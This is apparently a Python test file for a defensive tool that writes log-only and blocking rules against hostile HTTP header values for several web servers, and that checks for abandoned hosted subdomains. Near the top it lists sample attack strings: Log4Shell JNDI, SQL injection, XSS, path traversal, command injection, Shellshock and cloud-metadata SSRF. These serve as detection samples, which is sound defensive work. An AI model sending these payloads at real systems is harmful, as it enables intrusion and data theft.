#!/usr/bin/env python3
"""r34 zd: runtime blocking of one header (nginx, same log-only, end date and undo), rules printed for ModSecurity (bodies),
Apache httpd and Caddy; and telling whether an answering hosted site is yours from the service's own DNS proof records,
plus more nothing-is-set-up answers. Stand-ins on 127.0.0.1 and made-up DNS only. No network."""
import importlib.machinery
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest

sys.dont_write_bytecode = True
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)


def load(name, path):
    loader = importlib.machinery.SourceFileLoader(name, path)
    module = importlib.util.module_from_spec(importlib.util.spec_from_loader(name, loader))
    loader.exec_module(module)
    return module


vwb = load("vwb_zd", os.path.join(ROOT, "bin", "vorwatch-block"))
tb = load("tb_zd", os.path.join(HERE, "test_block.py"))
td = load("td_zd", os.path.join(HERE, "test_domain.py"))
ROUTE = "/shop/item/{any}"

# header values as an attacker would send them, raw (headers are not %-coded by browsers) or %-coded
HEADER_ATTACKS = [("template", "${jndi:ldap://a.example/x}"), ("template", "%24%7Bjndi:ldap://a.example/x%7D"), ("sql", "' or 1=1--"),
                  ("sql", "x' UNION SELECT password FROM users--"), ("sql", "1;drop table users"), ("script", "<script>alert(1)</script>"),
                  ("traversal", "../../etc/passwd"), ("traversal", "/etc/passwd"), ("command", "x;id"), ("command", "() { :; }; /bin/bash -c id"),
                  ("ssrf", "http://169.254.169.254/latest"), ("code", "phpinfo()"), ("object", "rO0ABXNy"), ("xml", "<!DOCTYPE a")]
HEADER_ORDINARY = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                   "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
                   "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "curl/8.5.0", "python-requests/2.31.0",
                   "https://example.com/search?q=shoes&page=2", "https://www.example.org/", "203.0.113.5, 198.51.100.7", "session=abc123; theme=dark",
                   "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0", "-", "Wget/1.21.4", "okhttp/4.12.0"]


class HeaderShapes(unittest.TestCase):
    def test_attacks_in_a_header_fit_and_ordinary_values_do_not(self):
        for shape, value in HEADER_ATTACKS:
            r = vwb.Rule(ROUTE, [shape], ["GET"], place="user-agent")
            self.assertTrue(r.fits(value), (shape, value))
        everything = vwb.Rule(ROUTE, list(vwb.SHAPES), ["GET"], place="referer")
        for value in HEADER_ORDINARY:
            self.assertFalse(everything.fits(value), value)

    def test_places_are_checked(self):
        self.assertEqual(vwb.parse_place("USER-AGENT"), "header:User-Agent")
        self.assertEqual(vwb.parse_place("header:x-api-key"), "header:X-Api-Key")
        for bad in ("header:Host", "header:a_b", "header:x\n", "header:", "header:" + "a" * 41, "header:-x", "Content-Length", None, 3):
            with self.assertRaises(vwb.Stop):
                vwb.parse_place(bad)

    def test_nginx_text_and_ids(self):
        a = vwb.Rule(ROUTE, ["sql"], ["GET"])
        h = vwb.Rule(ROUTE, ["sql"], ["GET"], place="user-agent")
        self.assertNotEqual(a.id, h.id)
        self.assertEqual(a.id, vwb.Rule(ROUTE, ["sql"], ["GET"], place="address").id)     # old state files keep their ids
        http, server = h.nginx()
        self.assertIn("map $http_user_agent $vw_%s_s {" % h.id, http)
        self.assertIn("map $request_uri $vw_%s_s {" % a.id, a.nginx()[0])
        self.assertIn("if ($vw_%s) { return 403; }" % h.id, server)
        self.assertNotIn("place", a.saved())
        self.assertEqual(h.saved()["place"], "header:User-Agent")
        for x in ("fail2ban", "cloudflare"):
            with self.assertRaises(vwb.Stop):
                getattr(h, x)()
        with self.assertRaises(vwb.Stop):
            vwb.Rule(ROUTE, ["sql"], ["POST"], place="body").nginx()

    def test_log_lines_give_the_header(self):
        line = b'198.51.100.7 - - [30/Dec/2026:10:00:00 +0000] "GET /shop/item/1 HTTP/1.1" 200 12 "https://r.example/" "x\\x22 y"'
        self.assertEqual(vwb.header_in(line, "User-Agent"), 'x" y')
        self.assertEqual(vwb.header_in(line, "Referer"), "https://r.example/")
        self.assertIsNone(vwb.header_in(line, "X-Forwarded-For"))
        common = b'198.51.100.7 - - [30/Dec/2026:10:00:00 +0000] "GET /shop/item/1 HTTP/1.1" 200 12'
        self.assertIsNone(vwb.header_in(common, "User-Agent"))
        caddy = json.dumps({"request": {"headers": {"X-Thing": ["${jndi:x}"]}}}).encode()
        self.assertEqual(vwb.header_in(caddy, "x-thing"), "${jndi:x}")
        self.assertEqual(vwb.header_in(caddy, "user-agent"), "")
        self.assertIsNone(vwb.header_in(b"{not json", "user-agent"))


class OtherServers(unittest.TestCase):
    def rules(self):
        for place in ("address", "user-agent", "header:X-Api-Thing", "body"):
            for shapes in ([s] for s in vwb.SHAPES):
                yield vwb.Rule(ROUTE, shapes, ["GET", "POST"], ["203.0.113.9"], place=place)

    def test_modsecurity_text(self):
        for r in self.rules():
            text = r.modsecurity()
            self.assertIn("pass,log", text)
            self.assertNotIn("deny", text.replace("change pass,log to deny", ""))
            for line in text.splitlines():
                self.assertLess(len(line), 7900)
                m = re.match(r'\s*SecRule (\S+) "@rx (.*)" "[^"]*"$', line)
                if m:
                    re.compile(m.group(2))
                    self.assertNotIn('"', m.group(2))
            want = {"address": "REQUEST_LINE", "body": "REQUEST_BODY"}.get(r.place, "REQUEST_HEADERS:" + r.place[7:])
            self.assertIn("    SecRule %s \"@rx" % want, text)
            ids = re.findall(r"id:(\d+)", text)
            self.assertTrue(all(1 <= int(i) <= 99999 for i in ids) and len(ids) == len(set(ids)))

    def test_apache_text(self):
        for r in self.rules():
            if r.place == "body":
                with self.assertRaises(vwb.Stop):
                    r.apache()
                continue
            text = r.apache()
            self.assertIn("RewriteRule ^ - [E=VORWATCH_%s:1]" % r.id, text)
            self.assertNotIn("\nRewriteRule ^ - [F]", text)                 # log-only as written
            conds = [l for l in text.splitlines() if l.startswith("RewriteCond %{") and "TIME" not in l]
            for l in conds:
                parts = l.split(" ")
                self.assertEqual(len(parts), 4, l)              # RewriteCond TestString Pattern [flags]: no space in a pattern
                re.compile(parts[2])
                self.assertNotIn("#", parts[2])
            self.assertTrue(conds[-1].endswith("[NC]") and all(c.endswith("[NC,OR]") for c in conds[2:-1]), text)

    def test_caddy_patterns_match_as_the_nginx_ones_do(self):
        samples = [v for _, v in tb.ATTACKS] + tb.ORDINARY + [v for _, v in HEADER_ATTACKS] + HEADER_ORDINARY
        samples += ["/shop/item/1?q=" + v for v in samples] + ["/shop/item/1", "/shop/item/1?x", "/shop/item/1/2", "/shop/items"]
        for table in (vwb.SHAPES, vwb.HEADER):
            for s, pats in table.items():
                for p in pats:
                    a, b = re.compile("(?i:%s)" % p), re.compile("(?i:%s)" % vwb.without_looking(p))
                    for v in samples:
                        self.assertEqual(bool(a.search(v)), bool(b.search(v)), (s, v))
        r = vwb.Rule(ROUTE, ["sql"], ["GET"])
        a, b = re.compile("(?i)^%s(?=[?#\\s]|$)" % r.path), re.compile("(?i)^" + vwb.without_looking(r.path + "(?=[?#\\s]|$)"))
        for v in samples:
            self.assertEqual(bool(a.search(v)), bool(b.search(v)), v)

    @unittest.skipUnless(shutil.which("go"), "no Go here to compile the patterns with RE2")
    def test_caddy_patterns_compile_in_go(self):
        pats = sorted({vwb.without_looking(p) for t in (vwb.SHAPES, vwb.HEADER) for ps in t.values() for p in ps} |
                      {vwb.without_looking(vwb.Rule(ROUTE, ["sql"]).path + "(?=[?#\\s]|$)")})
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        with open(os.path.join(d, "re2.go"), "w") as f:
            f.write('package main\nimport ("bufio";"fmt";"os";"regexp")\nfunc main(){s:=bufio.NewScanner(os.Stdin);s.Buffer(make([]byte,1<<20),1<<20);'
                    'n:=0;for s.Scan(){if _,e:=regexp.Compile("(?i)"+s.Text());e!=nil{fmt.Println("BAD",e);os.Exit(1)};n++};fmt.Println("OK",n)}\n')
        env = dict(os.environ, GOCACHE=os.path.join(d, "cache"), GOPATH=os.path.join(d, "gopath"), GOTOOLCHAIN="local", GOPROXY="off", GOFLAGS="", GO111MODULE="off")
        r = subprocess.run(["go", "run", os.path.join(d, "re2.go")], input="\n".join(pats), capture_output=True, text=True, env=env, timeout=300)
        self.assertEqual(r.stdout.strip(), "OK %d" % len(pats), r.stdout + r.stderr)

    def test_caddy_text(self):
        for r in self.rules():
            if r.place == "body":
                with self.assertRaises(vwb.Stop):
                    r.caddy()
                continue
            text = r.caddy()
            self.assertIn("log_append @vorwatch_%s_s vorwatch_rule %s" % (r.id, r.id), text)
            self.assertIn("    # respond @vorwatch_%s_s 403" % r.id, text)
            self.assertNotRegex(text, r"\(\?<?[=!]")
            self.assertIn("    not remote_ip 203.0.113.9/32\n", text)

    def test_command_line(self):
        def vw(*args):
            return subprocess.run([sys.executable, "-I", os.path.join(ROOT, "bin", "vorwatch-block")] + list(args), capture_output=True, text=True, timeout=60)
        for kind in ("modsecurity", "apache", "caddy", "nginx"):
            r = vw("--route", ROUTE, "--shape", "sql", "--in", "user-agent", "--for", kind)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertIn("Nothing was changed", r.stdout)
        r = vw("--route", ROUTE, "--shape", "sql", "--in", "body", "--for", "modsecurity", "--method", "POST")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("not seen by this rule", r.stdout)
        r = vw("--route", ROUTE, "--shape", "sql", "--in", "body")
        self.assertEqual(r.returncode, 2)
        self.assertIn("cannot read a request body", r.stderr)
        r = vw("--route", ROUTE, "--shape", "sql", "--for", "haproxy")
        self.assertEqual(r.returncode, 2)


@unittest.skipIf(os.name == "nt", "files and locks are tested on Linux")
class HeaderInPlace(tb.InPlace):
    """the same log-only, enforce and undo as the address rules, with the stand-in nginx of test_block"""

    def test_log_only_first_then_enforce_then_undo(self):
        os.makedirs(self.rules, 0o755)
        with open(self.rules + "/keep.conf", "wb") as f:              # a file of the user's in the folder stays as it was
            f.write(b"# mine\n")
        before = {n: open(os.path.join(self.rules, n), "rb").read() for n in os.listdir(self.rules)}
        self.vw("apply", "--route", ROUTE, "--shape", "template", "--in", "user-agent", "--yes")
        i = re.search(r"^(b[0-9a-f]{8}): log-only", self.out, re.M).group(1)
        self.assertIn("in the User-Agent header", self.out)
        line = '%s - - [%s] "GET /shop/item/1 HTTP/1.1" 200 12 "-" "%s"\n'
        with open(self.log, "a") as f:
            f.write(line % (tb.OUTSIDE, tb.stamp(), "${jndi:ldap://a.example/x}") + line % (tb.OUTSIDE, tb.stamp(), "Mozilla/5.0"))
        out = self.vw("list")
        self.assertIn("2 request(s) to the route", out)
        self.assertIn("1 would be blocked", out)
        self.assertIn("BLOCKING", self.vw("enforce", i, "--allow", tb.ADMIN, "--yes"))
        with open(self.rules + "/http-%s.conf" % i) as f:
            self.assertIn("map $http_user_agent $vw_%s_s {" % i, f.read())
        self.vw("undo", i)
        after = {n: open(os.path.join(self.rules, n), "rb").read() for n in os.listdir(self.rules) if n not in ("state.json", ".lock")}
        self.assertEqual(after, before)

    def test_a_header_the_log_does_not_hold_is_never_enforced(self):
        self.vw("apply", "--route", ROUTE, "--shape", "sql", "--in", "header:X-Api-Thing", "--yes")
        i = re.search(r"^(b[0-9a-f]{8}): log-only", self.out, re.M).group(1)
        with open(self.log, "a") as f:
            f.write(tb.combined("/shop/item/1"))
        self.assertIn("logged without the X-Api-Thing header", self.vw("list", code=2))
        self.assertIn("not enforced", self.vw("enforce", i, "--allow", tb.ADMIN, "--yes", code=2))
        self.assertEqual((self.files(), self.called()), ([], []))

    def test_caddy_json_logs_hold_any_header(self):
        self.vw("apply", "--route", ROUTE, "--shape", "sql", "--in", "header:X-Api-Thing", "--yes")
        with open(self.log, "a") as f:
            for v in ("' or 1=1--", "fine"):
                f.write(json.dumps({"ts": time.time(), "status": 200, "request": {"uri": "/shop/item/1", "method": "GET", "remote_ip": tb.OUTSIDE,
                                                                                  "headers": {"X-Api-Thing": [v]}}}) + "\n")
        out = self.vw("list")
        self.assertIn("2 request(s) to the route", out)
        self.assertIn("1 would be blocked", out)

    def test_a_body_rule_is_never_put_in(self):
        self.assertIn("printed only", self.vw("apply", "--route", ROUTE, "--shape", "sql", "--in", "body", "--yes", code=2))
        self.assertFalse(os.path.exists(self.rules + "/state.json"))

    def test_an_old_state_file_still_reads(self):
        i = self.apply()
        with open(self.rules + "/state.json") as f:
            self.assertNotIn("place", f.read())
        self.assertIn(i, self.vw("list"))


# ---------------------------------------------------------------- whose hosted site is it

class Owner(td.Web):
    def test_verified_github_domain_is_yours_without_a_proof_file(self):
        self.on("domain-web")
        self.dns(dict(self.zone(), **{"_github-pages-challenge-me.mine.example": {"TXT": ["0123456789abcdef"]}}))
        self.env["VORWATCH_HOSTING_OWNER"] = "github:me"
        finds, _, errors, out = self.cli()
        self.assertEqual(sorted((f[3].split(".")[0], f[2]) for f in finds), [("bucket", "HIGH"), ("gone", "HIGH")], out)
        left = [l for l in out.splitlines() if "not checked whether" in l][0]
        for name in ("live", "words", "cross"):
            self.assertNotIn(name + ".mine.example", left)
        self.assertIn("other.mine.example", left)
        self.assertEqual(errors, [])

    def zone(self):
        zone = {"mine.example": td.GOOD}
        for name, target in {"gone": "me.github.io", "bucket": "b.s3-website-eu-west-1.amazonaws.com", "live": "me.github.io",
                             "words": "me.github.io", "cross": "me.github.io", "other": "x.netlify.app"}.items():
            zone[name + ".mine.example"], zone[target] = {"CNAME": target}, {"A": ["192.0.2.4"]}
        return zone

    def test_no_record_or_another_account_stays_unknown(self):
        self.on("domain-web")
        for owner, records in (("github:me", {}), ("github:someone", {"_github-pages-challenge-someone.mine.example": {"TXT": ["x"]}}),
                               ("github:me", {"_github-pages-challenge-me.mine.example": {"TXT": [""]}})):
            s = self.dns(dict(self.zone(), **records))
            self.env["VORWATCH_HOSTING_OWNER"] = owner
            finds, _, errors, out = self.cli()
            left = [l for l in out.splitlines() if "not checked whether" in l][0]
            for name in ("live", "words", "cross"):
                self.assertIn(name + ".mine.example", left, (owner, out))

    def test_off_unless_owners_are_set(self):
        s = self.dns(self.zone())
        self.cli()
        self.assertFalse([q for q in s.asked if q[1] == "TXT"])
        self.env["VORWATCH_HOSTING_OWNER"] = "github:me azure:nothex heroku:a.example.com bitbucket:me"
        _, _, errors, out = self.cli()
        self.assertTrue(any("3 value(s) in VORWATCH_HOSTING_OWNER" in e for e in errors), out)

    def test_azure_and_heroku(self):
        self.on("domain-web")
        vid = "0123456789ABCDEF0123456789ABCDEF"
        zone = {"mine.example": td.GOOD, "app.mine.example": {"CNAME": "a1.azurewebsites.net"}, "a1.azurewebsites.net": {"A": ["192.0.2.4"]},
                "asuid.app.mine.example": {"TXT": [vid]}, "h.mine.example": {"CNAME": "x-1.herokudns.com"}, "x-1.herokudns.com": {"A": ["192.0.2.4"]},
                "h2.mine.example": {"CNAME": "y-2.herokudns.com"}, "y-2.herokudns.com": {"A": ["192.0.2.4"]}}
        self.dns(zone)
        self.env["VORWATCH_CT_KNOWN"] = "app.mine.example h.mine.example h2.mine.example"
        self.env["VORWATCH_SITE_PROOF"] = "made-up-word-0123456789"
        td.Web.pages = {"h2.mine.example": (200, b"a site"), "h.mine.example": (200, b"my app")}
        self.env["VORWATCH_HOSTING_OWNER"] = "azure:%s heroku:x-1.herokudns.com" % vid.lower()
        finds, _, errors, out = self.cli()
        hosts = {h for h, _ in td.Web.seen}
        self.assertEqual([p for h, p in td.Web.seen if h == "app.mine.example"], ["/"])   # yours: only App Service's nothing-here answer, no proof file
        self.assertEqual([p for h, p in td.Web.seen if h == "h.mine.example"], ["/"])     # only Heroku's nothing-here answer
        self.assertNotIn("h.mine.example", out.split("not checked whether")[-1] if "not checked whether" in out else "")
        self.assertEqual([(f[3], f[2]) for f in finds], [("h2.mine.example", "MEDIUM")], out)   # no proof file, not verified
        self.env["VORWATCH_HOSTING_OWNER"] = "azure:%s" % ("F" * 32)
        td.Web.seen[:] = []
        finds, _, errors, out = self.cli()
        self.assertIn("app.mine.example", {h for h, _ in td.Web.seen})

    def test_more_nothing_here_answers(self):
        self.on("domain-web")
        zone = {"mine.example": td.GOOD}
        cases = {"hk": ("old.herokuapp.com", 404, b'<iframe src="//www.herokucdn.com/error-pages/no-such-app.html"></iframe>', True),
                 "fy": ("x.global.ssl.fastly.net", 500, b"Fastly error: unknown domain: fy.mine.example.", True),
                 "fy2": ("y.global.ssl.fastly.net", 404, b"Fastly error: unknown domain: fy2.mine.example.", False),
                 "nf": ("z.netlify.app", 404, b"Not Found - Request ID: 01ABC", False),   # also Netlify's ordinary 404
                 "vc": ("w.vercel.app", 404, b"The deployment could not be found. DEPLOYMENT_NOT_FOUND", True),
                 "sh": ("s.myshopify.com", 404, b"Sorry, this shop is currently unavailable.", True),
                 "ok": ("live.netlify.app", 200, b"Not Found - Request ID: in a blog post", False)}
        td.Web.pages = {}
        for name, (target, status, body, _) in cases.items():
            zone[name + ".mine.example"], zone[target] = {"CNAME": target}, {"A": ["192.0.2.4"]}
            td.Web.pages[name + ".mine.example"] = (status, body)
        self.dns(zone)
        self.env["VORWATCH_CT_KNOWN"] = " ".join(n + ".mine.example" for n in cases)
        finds, _, errors, out = self.cli()
        self.assertEqual(sorted(f[3].split(".")[0] for f in finds), sorted(n for n, c in cases.items() if c[3]), out)
        self.assertTrue(all(f[2] == "HIGH" for f in finds))
        self.assertEqual(errors, [])


# only the tests written here run; the inherited ones run in their own files
for _cls, _base in ((HeaderInPlace, tb.InPlace), (Owner, td.Web)):
    for _name in dir(_base):
        if _name.startswith("test") and _name not in _cls.__dict__:
            setattr(_cls, _name, None)
del _cls, _base, _name


class Docs(unittest.TestCase):
    def test_new_requests_are_listed(self):
        with open(os.path.join(ROOT, "docs", "CLOUD-AND-PRIVACY.md"), encoding="utf-8") as f:
            text = f.read()
        self.assertIn("VORWATCH_HOSTING_OWNER", text)
        self.assertIn("_github-pages-challenge-", text)
        self.assertIn("asuid.", text)


if __name__ == "__main__":
    unittest.main()
